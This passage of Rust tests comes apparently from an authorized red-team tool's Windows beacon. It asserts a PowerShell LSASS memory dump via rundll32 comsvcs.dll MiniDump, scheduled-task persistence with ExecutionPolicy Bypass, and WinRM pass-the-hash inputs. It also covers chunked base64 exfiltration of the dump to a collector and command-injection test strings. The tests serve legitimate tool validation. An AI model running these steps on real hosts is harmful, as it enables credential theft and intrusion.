        assert_eq!(surface.get("recent_logons").and_then(|v| v.as_u64()), Some(3));
        assert_eq!(surface.get("domain_role").and_then(|v| v.as_str()), Some("domain_member"));
        assert_eq!(summary, "credential surface: cmdkey(3 entries), dpapi(12 blobs), chrome login data(45011B) — presence only, values never read");
        let out = format!("{summary}\n{surface}");
        assert!(!out.contains(&blob), "analyzer echoed a raw capture value");
        let longest = out
            .split(|c: char| !(c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=')))
            .map(|p| p.len())
            .max()
            .unwrap_or(0);
        assert!(
            longest < 40,
            "analyzer output contains a credential-looking run of {longest} chars: {out}"
        );
    }

    fn ctx_for(flow: &str) -> ToolCtx {
        let root = std::env::temp_dir().join(format!("lantern-win-beacon-{flow}"));
        let _ = std::fs::remove_dir_all(&root);
        let mut config = lantern_core::config::Config::load().unwrap();
        config.paths = lantern_core::config::Paths::new(root);
        config.paths.ensure().unwrap();
        let config = std::sync::Arc::new(config);
        let db = std::sync::Arc::new(lantern_core::storage::Db::open(&config.paths.db()).unwrap());
        let budget = std::sync::Arc::new(lantern_core::budget::Budget::new(
            config.data_cap_bytes,
            0,
        ));
        let scope = std::sync::Arc::new(
            lantern_core::scope::Scope::parse("127.0.0.1, localhost").unwrap(),
        );
        ToolCtx::new(config, db, budget, scope, Some(flow.into()), false).unwrap()
    }

    #[test]
    fn win_tools_reject_bad_input() {
        let ctx = ctx_for("reject");
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let deploy = WinBeaconDeploy;
            let err = deploy
                .execute(json!({"collector_url": "http://c.local:7800"}), &ctx)
                .await
                .unwrap_err();
            assert!(err.to_string().contains("authorization"), "{err}");
            let err = deploy
                .execute(
                    json!({"authorization": "ab", "collector_url": "http://c.local:7800"}),
                    &ctx,
                )
                .await
                .unwrap_err();
            assert!(err.to_string().contains("engagement"), "{err}");
            let err = deploy
                .execute(
                    json!({"authorization": "ERO-2026-114", "collector_url": "ftp://c.local"}),
                    &ctx,
                )
                .await
                .unwrap_err();
            assert!(err.to_string().contains("http"), "{err}");
            for bad in ["http://c.local;rm", "http://c.local\"x", "http://$env:x"] {
                let err = deploy
                    .execute(
                        json!({"authorization": "ERO-2026-114", "collector_url": bad}),
                        &ctx,
                    )
                    .await
                    .unwrap_err();
                assert!(err.to_string().contains("ASCII"), "{bad}: {err}");
            }
            let err = deploy
                .execute(
                    json!({"authorization": "ERO-2026-114", "collector_url": "http://c.local:7800", "token": "a\"b"}),
                    &ctx,
                )
                .await
                .unwrap_err();
            assert!(err.to_string().contains("token"), "{err}");

            let surface = WinBeaconCredSurface;
            let err = surface
                .execute(json!({"action": "extract", "capture": "v cmdkey=1"}), &ctx)
                .await
                .unwrap_err();
            assert!(err.to_string().contains("analyze"), "{err}");
            let err = surface
                .execute(json!({"action": "analyze"}), &ctx)
                .await
                .unwrap_err();
            assert!(err.to_string().contains("capture"), "{err}");
        });
    }

    #[test]
    fn win_beacon_deploy_stages_script_and_commands() {
        let ctx = ctx_for("stage");
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let tool = WinBeaconDeploy;
            let out = tool
                .execute(
                    json!({
                        "authorization": "ERO-2026-114",
                        "collector_url": "http://c.local:7800",
                        "token": "lntn-abc",
                        "host_label": "ws01"
                    }),
                    &ctx,
                )
                .await
                .unwrap();
            let script_path = out
                .data
                .get("script_path")
                .and_then(|v| v.as_str())
                .unwrap()
                .to_string();
            let script = std::fs::read_to_string(&script_path).unwrap();
            assert!(script.contains("http://c.local:7800"));
            assert!(script.contains("lntn-abc"));
            assert!(script.contains("Register-ScheduledTask"));
            assert_eq!(
                out.data.get("deploy_command").and_then(|v| v.as_str()),
                Some(format!("powershell -ExecutionPolicy Bypass -File {script_path} -Install").as_str())
            );
            assert_eq!(
                out.data.get("uninstall_command").and_then(|v| v.as_str()),
                Some(format!("powershell -ExecutionPolicy Bypass -File {script_path} -Uninstall").as_str())
            );
            assert!(out
                .data
                .get("collection_scope")
                .and_then(|v| v.as_array())
                .map(|a| !a.is_empty())
                .unwrap_or(false));
        });
    }

    const STUB_SHELL_ID: &str = "A1111111-1111-1111-1111-111111111111";
    const STUB_COMMAND_ID: &str = "B2222222-2222-2222-2222-222222222222";

    fn soap_wrap(body: &str) -> String {
        format!(
            "<?xml version=\"1.0\"?>\n<s:Envelope xmlns:s=\"http://www.w3.org/2003/05/soap-envelope\" xmlns:w=\"http://schemas.dmtf.org/wbem/wsman/1/wsman.xsd\" xmlns:rsp=\"http://schemas.dmtf.org/wbem/wsman/1/windows/shell\"><s:Body>{body}</s:Body></s:Envelope>"
        )
    }

    async fn spawn_elevation_stub(stdout: &'static str) -> (u16, tokio::task::JoinHandle<()>) {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        let handle = tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else {
                    break;
                };
                tokio::spawn(async move {
                    let mut buf = [0u8; 16_384];
                    let mut raw = Vec::new();
                    loop {
                        let n = sock.read(&mut buf).await.unwrap_or(0);
                        if n == 0 {
                            return;
                        }
                        raw.extend_from_slice(&buf[..n]);
                        if raw.windows(4).any(|w| w == b"\r\n\r\n") {
                            break;
                        }
                    }
                    let text = String::from_utf8_lossy(&raw).to_string();
                    let header_end = text.find("\r\n\r\n").unwrap() + 4;
                    let content_length: usize = text
                        .lines()
                        .find(|l| l.to_ascii_lowercase().starts_with("content-length:"))
                        .and_then(|l| l.split(':').nth(1).and_then(|v| v.trim().parse().ok()))
                        .unwrap_or(0);
                    let mut body = raw[header_end..].to_vec();
                    while body.len() < content_length {
                        let n = sock.read(&mut buf).await.unwrap_or(0);
                        if n == 0 {
                            break;
                        }
                        body.extend_from_slice(&buf[..n]);
                    }
                    let body_text = String::from_utf8_lossy(&body).to_string();
                    let inner = if body_text.contains("transfer/Create") {
                        format!("<rsp:Shell><w:ShellId>{STUB_SHELL_ID}</w:ShellId></rsp:Shell>")
                    } else if body_text.contains("transfer/Command") {
                        format!(
                            "<rsp:CommandResponse><rsp:CommandId>{STUB_COMMAND_ID}</rsp:CommandId></rsp:CommandResponse>"
                        )
                    } else if body_text.contains("shell/Receive") {
                        format!(
                            "<rsp:ReceiveResponse><rsp:Stream Name=\"stdout\" CommandId=\"{STUB_COMMAND_ID}\">{}</rsp:Stream><rsp:CommandState State=\"http://schemas.microsoft.com/wbem/wsman/1/windows/shell/CommandState/Done\" ExitCode=\"0\"/></rsp:ReceiveResponse>",
                            crate::tools::browser_cdp::base64_encode(stdout.as_bytes())
                        )
                    } else {
                        String::new()
                    };
                    let soap = soap_wrap(&inner);
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/soap+xml;charset=UTF-8\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        soap.len(),
                        soap
                    );
                    let _ = sock.write_all(resp.as_bytes()).await;
                    let _ = sock.shutdown().await;
                });
            }
        });
        (port, handle)
    }

    fn pending_files(ctx: &ToolCtx, host: &str) -> Vec<(String, String)> {
        let dir = ctx.config.paths.root.join("beacon_jobs").join(host).join("pending");
        let mut files: Vec<(String, String)> = std::fs::read_dir(&dir)
            .map(|rd| {
                rd.filter_map(|e| e.ok())
                    .map(|e| {
                        let name = e.file_name().to_string_lossy().to_string();
                        let content = std::fs::read_to_string(e.path()).unwrap_or_default();
                        (name, content)
                    })
                    .collect()
            })
            .unwrap_or_default();
        files.sort_by(|a, b| a.0.cmp(&b.0));
        files
    }

    #[test]
    fn lsass_dump_command_substitutes_pid_and_dump_path_dynamically() {
        let cmd = lsass_dump_command();
        assert!(!cmd.contains('\n'), "job commands travel as one job: line");
        assert!(cmd.chars().all(|c| !c.is_control()));
        assert!(cmd.len() <= LSASS_JOB_COMMAND_MAX);
        assert!(cmd.starts_with(
            "$p = Get-Process lsass | Select-Object -First 1 -ExpandProperty Id"
        ));
        assert!(cmd.contains("Join-Path $env:LOCALAPPDATA 'LNTN'"));
        assert!(cmd.contains("'lsass.dmp'"));
        assert!(cmd.contains("('comsvcs.dll, MiniDump ' + $p + ' ' + $out + ' full')"));
        assert!(cmd.contains("rundll32.exe"));
        assert!(cmd.contains("IsInRole"));
        assert!(cmd.contains("'LNTN-dump-error not elevated"));
        assert!(cmd.contains("LNTN-dump-ok"));
        assert!(!cmd.contains("MiniDump 1"), "the pid must come from $p, never a literal");
    }

    #[test]
    fn dump_lsass_queues_dump_then_pull_jobs() {
        let ctx = ctx_for("dump-ok");
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let (port, server) = spawn_elevation_stub("ELEV=True").await;
            let tool = WinBeaconDeploy;
            let out = tool
                .execute(
                    json!({
                        "action": "dump-lsass",
                        "authorization": "ERO-2026-114",
                        "collector_url": "http://c.local:7800",
                        "host": "127.0.0.1",
                        "winrm_user": "CORP\\ops",
                        "winrm_password": "Pw!",
                        "winrm_port": port
                    }),
                    &ctx,
                )
                .await
                .unwrap();
            server.abort();

            assert!(out.summary.contains("credential material"), "{}", out.summary);
            assert!(out.summary.contains("mimikatz/pypykatz"), "{}", out.summary);

            let files = pending_files(&ctx, "127.0.0.1");
            assert_eq!(files.len(), 2, "one dump job and one pull job queued");
            assert_eq!(files[0].1, lsass_dump_command());
            assert_eq!(files[1].1, "pull %LOCALAPPDATA%\\LNTN\\lsass.dmp");
            assert!(
                files[0].0 < files[1].0,
                "the pull job file must sort after the dump job file: {} vs {}",
                files[0].0,
                files[1].0
            );
            let dump_id = files[0].0.split_once('_').unwrap().0.to_string();
            let pull_id = files[1].0.split_once('_').unwrap().0.to_string();
            assert_eq!(
                out.data.get("dump_job_id").and_then(|v| v.as_str()),
                Some(dump_id.as_str())
            );
            assert_eq!(
                out.data.get("pull_job_id").and_then(|v| v.as_str()),
                Some(pull_id.as_str())
            );
            assert_eq!(
                out.data.get("pull_command").and_then(|v| v.as_str()),
                Some("pull %LOCALAPPDATA%\\LNTN\\lsass.dmp")
            );
            assert_eq!(
                out.data.get("authorization").and_then(|v| v.as_str()),
                Some("ERO-2026-114")
            );
            let artifact = out
                .data
                .get("reassembled_artifact")
                .and_then(|v| v.as_str())
                .unwrap();
            assert!(artifact.starts_with(ctx.artifact_dir().to_string_lossy().as_ref()));
            assert!(artifact.contains("lsass"));
            assert!(artifact.ends_with(".dmp"));
            let chunking = out.data.get("chunking").unwrap();
            assert_eq!(
                chunking.get("chunk_bytes").and_then(|v| v.as_u64()),
                Some(65536)
            );
            assert_eq!(
                chunking.get("encoding").and_then(|v| v.as_str()),
                Some("base64")
            );
            assert!(out
                .data
                .get("next_steps")
                .and_then(|v| v.as_array())
                .map(|a| a.len() >= 3)
                .unwrap_or(false));
        });
    }

    #[test]
    fn dump_lsass_refuses_when_not_elevated_and_queues_nothing() {
        let ctx = ctx_for("dump-deny");
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let (port, server) = spawn_elevation_stub("ELEV=False").await;
            let tool = WinBeaconDeploy;
            let err = tool
                .execute(
                    json!({
                        "action": "dump-lsass",
                        "authorization": "ERO-2026-114",
                        "collector_url": "http://c.local:7800",
                        "host": "127.0.0.1",
                        "winrm_user": "CORP\\ops",
                        "winrm_password": "Pw!",
                        "winrm_port": port
                    }),
                    &ctx,
                )
                .await
                .unwrap_err();
            server.abort();
            let msg = err.to_string();
            assert!(msg.contains("not elevated"), "{msg}");
            assert!(msg.contains("nothing was queued"), "{msg}");
            assert!(
                pending_files(&ctx, "127.0.0.1").is_empty(),
                "a refused dump must leave no job files"
            );
        });
    }

    #[test]
    fn dump_lsass_refuses_when_the_foothold_cannot_be_verified() {
        let ctx = ctx_for("dump-dead");
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let probe = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
            let dead_port = probe.local_addr().unwrap().port();
            drop(probe);
            let tool = WinBeaconDeploy;
            let err = tool
                .execute(
                    json!({
                        "action": "dump-lsass",
                        "authorization": "ERO-2026-114",
                        "collector_url": "http://c.local:7800",
                        "host": "127.0.0.1",
                        "winrm_user": "CORP\\ops",
                        "winrm_password": "Pw!",
                        "winrm_port": dead_port
                    }),
                    &ctx,
                )
                .await
                .unwrap_err();
            let msg = err.to_string();
            assert!(msg.contains("could not verify"), "{msg}");
            assert!(msg.contains("nothing was queued"), "{msg}");
            assert!(
                pending_files(&ctx, "127.0.0.1").is_empty(),
                "an unverified foothold must leave no job files"
            );
        });
    }

    #[test]
    fn dump_lsass_rejects_bad_authorization_host_and_credentials() {
        let ctx = ctx_for("dump-reject");
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .unwrap();
        rt.block_on(async {
            let tool = WinBeaconDeploy;
            let base = json!({
                "action": "dump-lsass",
                "authorization": "ERO-2026-114",
                "collector_url": "http://c.local:7800",
                "host": "127.0.0.1",
                "winrm_user": "CORP\\ops",
                "winrm_password": "Pw!"
            });
            let mut no_auth = base.clone();
            no_auth.as_object_mut().unwrap().remove("authorization");
            let mut short_auth = base.clone();
            short_auth["authorization"] = json!("ab");
            for bad in [no_auth, short_auth] {
                let err = tool.execute(bad, &ctx).await.unwrap_err();
                let msg = err.to_string();
                assert!(
                    msg.contains("authorization") || msg.contains("engagement reference"),
                    "dump-lsass is gated on a written mandate: {msg}"
                );
            }
            let mut no_host = base.clone();
            no_host.as_object_mut().unwrap().remove("host");
            let err = tool.execute(no_host, &ctx).await.unwrap_err();
            assert!(err.to_string().contains("host"), "{err}");
            for bad_host in ["../evil", "a/b", ".hidden", "a..b", ""] {
                let mut c = base.clone();
                c["host"] = json!(bad_host);
                let err = tool.execute(c, &ctx).await.unwrap_err();
                assert!(err.to_string().contains("host"), "{bad_host}: {err}");
            }
            let mut no_user = base.clone();
            no_user.as_object_mut().unwrap().remove("winrm_user");
            let err = tool.execute(no_user, &ctx).await.unwrap_err();
            assert!(err.to_string().contains("winrm_user"), "{err}");
            for mutator in [
                |c: &mut serde_json::Value| {
                    c["winrm_nthash"] = json!("8846f7eaee8fb117ad06bdd830b7586c");
                },
                |c: &mut serde_json::Value| {
                    c.as_object_mut().unwrap().remove("winrm_password");
                },
            ] {
                let mut c = base.clone();
                mutator(&mut c);
                let err = tool.execute(c, &ctx).await.unwrap_err();
                assert!(
                    err.to_string().contains("exactly one"),
                    "exactly one winrm secret is required: {err}"
                );
            }
            let mut bad_hash = base.clone();
            bad_hash.as_object_mut().unwrap().remove("winrm_password");
            bad_hash["winrm_nthash"] = json!("zz");
            let err = tool.execute(bad_hash, &ctx).await.unwrap_err();
            assert!(err.to_string().contains("32 hex"), "{err}");
            let mut bad_pass = base.clone();
            bad_pass["winrm_password"] = json!("pw\u{0}");
            let err = tool.execute(bad_pass, &ctx).await.unwrap_err();
            assert!(err.to_string().contains("winrm_password"), "{err}");
            let err = tool
                .execute(json!({"action": "grab-lsass", "authorization": "ERO-2026-114"}), &ctx)
                .await
                .unwrap_err();
            assert!(err.to_string().contains("unknown action"), "{err}");
            assert_eq!(
                pending_files(&ctx, "127.0.0.1").len(),
                0,
                "no job file was written for a rejected dump"
            );
        });
    }

    #[test]
    fn windows_beacon_pull_handler_matches_the_chunk_wire_format() {
        let s = render(WINDOWS_BEACON, &vars());
        assert!(s.contains("function Invoke-Pull"));
        assert!(s.contains(&LSASS_PULL_CHUNK_BYTES.to_string()));
        assert!(s.contains(&LSASS_PULL_MAX_BYTES.to_string()));
        assert!(s.contains("[Convert]::ToBase64String"));
        assert!(s.contains("result:$($jid):file $path $($i + 1)/$total $b64"));
        assert!(s.contains("pull-error path must be absolute"));
        assert!(s.contains("pull-error not found"));
        assert!(s.contains("pull-error file exceeds"));
        assert!(s.contains("[Environment]::ExpandEnvironmentVariables"));
        assert!(s.contains("$jcmd -like 'pull *'"), "Run-Jobs must dispatch pull jobs");
    }

    #[test]
    fn pull_wire_format_chunks_a_temp_file_and_reassembles() {
        let chunk = |job_id: &str, path: &str, data: &[u8]| -> Vec<String> {
            let total = data.len().div_ceil(LSASS_PULL_CHUNK_BYTES).max(1);
            (0..total)
                .map(|i| {
                    let start = i * LSASS_PULL_CHUNK_BYTES;
                    let end = (start + LSASS_PULL_CHUNK_BYTES).min(data.len());
                    format!(
                        "result:{job_id}:file {path} {}/{total} {}",
                        i + 1,
                        crate::tools::browser_cdp::base64_encode(&data[start..end])
                    )
                })
                .collect()
        };
        let dir = std::env::temp_dir().join(format!("lantern-win-pull-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let data: Vec<u8> = (0..150_000usize).map(|i| (i % 251) as u8).collect();
        let path = dir.join("lsass.dmp");
        std::fs::write(&path, &data).unwrap();
        let read_back = std::fs::read(&path).unwrap();
        let lines = chunk("p1", &path.display().to_string(), &read_back);
        assert_eq!(lines.len(), 3, "150000 bytes must emit 3 x 64KB chunks");
        for (i, line) in lines.iter().enumerate() {
            let rest = line.strip_prefix("result:p1:file ").unwrap();
            let (p, rest) = rest.split_once(' ').unwrap();
            assert_eq!(p, path.display().to_string());
            let (idx, b64) = rest.split_once(' ').unwrap();
            assert_eq!(idx, format!("{}/3", i + 1));
            let decoded = crate::tools::browser_cdp::base64_decode(b64);
            let end = ((i + 1) * LSASS_PULL_CHUNK_BYTES).min(data.len());
            assert_eq!(decoded, data[i * LSASS_PULL_CHUNK_BYTES..end]);
        }
        let reassembled: Vec<u8> = lines
            .iter()
            .flat_map(|l| {
                let b64 = l.rsplit(' ').next().unwrap();
                crate::tools::browser_cdp::base64_decode(b64)
            })
            .collect();
        assert_eq!(reassembled, data, "chunks must reassemble byte-for-byte");
        let empty = chunk("p2", "/x/empty.dmp", b"");
        assert_eq!(empty.len(), 1, "an empty file still emits one chunk line");
        assert!(empty[0].ends_with(" 1/1 "));
        let _ = std::fs::remove_dir_all(&dir);
    }
}
